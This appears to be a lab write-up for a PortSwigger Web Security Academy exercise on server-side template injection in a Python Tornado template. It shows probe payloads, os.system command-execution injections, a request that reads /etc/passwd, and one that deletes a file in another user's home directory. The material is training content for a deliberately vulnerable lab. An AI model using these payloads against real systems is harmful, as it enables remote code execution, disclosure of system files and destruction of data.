---
title: "Basic SSTI in a Python Code Context | PortSwigger"
description: >-
  Basic SSTI in a Python Code Context notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: brackets-curly
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic SSTI in a Python Code Context

### Basic Server-side Template Injection (code Context)

{% embed URL="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context" %}

This lab presents a vulnerability **Server-Side Template Injection (SSTI)** due to unsecured use of a **Tornadotemplate**. /
The goal is to run arbitrary code via the template engine, then delete the `morale.txt` file located in Carlos' personal directory.

A test account is provided: **wiener:peter**.

#### **Application Analysis**

In the section that defines how the user wishes to be displayed during a comment, it is possible to modify the parameter transmitted:

<figure><img src="../../.gitbook/assets/image (285).png" alt="" width="563"><figcaption></figcaption></figure>

The error returned by the server confirms the presence of a **Python/Tornado** engine, suggesting a template injection.

```bash
blog-post-author-display=user.JAAJAJAJ&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```

<figure><img src="../../.gitbook/assets/image (286).png" alt="" width="551"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (287).png" alt=""><figcaption></figcaption></figure>

{% embed URL="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md#tornado---basic-injection" %}

#### **Tests D'injection Basique**

To check if the template is interpreted:

```python
{{7*7}}
}}{{7*7
```

The rendering confirms the injection: the calculation is performed by the template engine.

<figure><img src="../../.gitbook/assets/image (288).png" alt=""><figcaption></figcaption></figure>

#### **Order Execution**

Tornado allows the import of modules directly into the template

```python
{{os.system('whoami')}}
{%import os%}{{os.system('whoami')}}
```

#### **Read File `/etc/passwd`**

Injection adapted to the vulnerable parameter

{% code overflow="wrap" %}
```python
blog-post-author-display=user.name}}{%import os%}{{os.system('cat /etc/passwd')}&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (289).png" alt=""><figcaption></figcaption></figure>

#### **Deleted Moral File. Txt**

Final order to validate the lab:

{% code overflow="wrap" %}
```bash
blog-post-author-display=user.name}}{%import os%}{{os.system('rm /home/carlos/morale.txt')}&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```
{% endcode %}
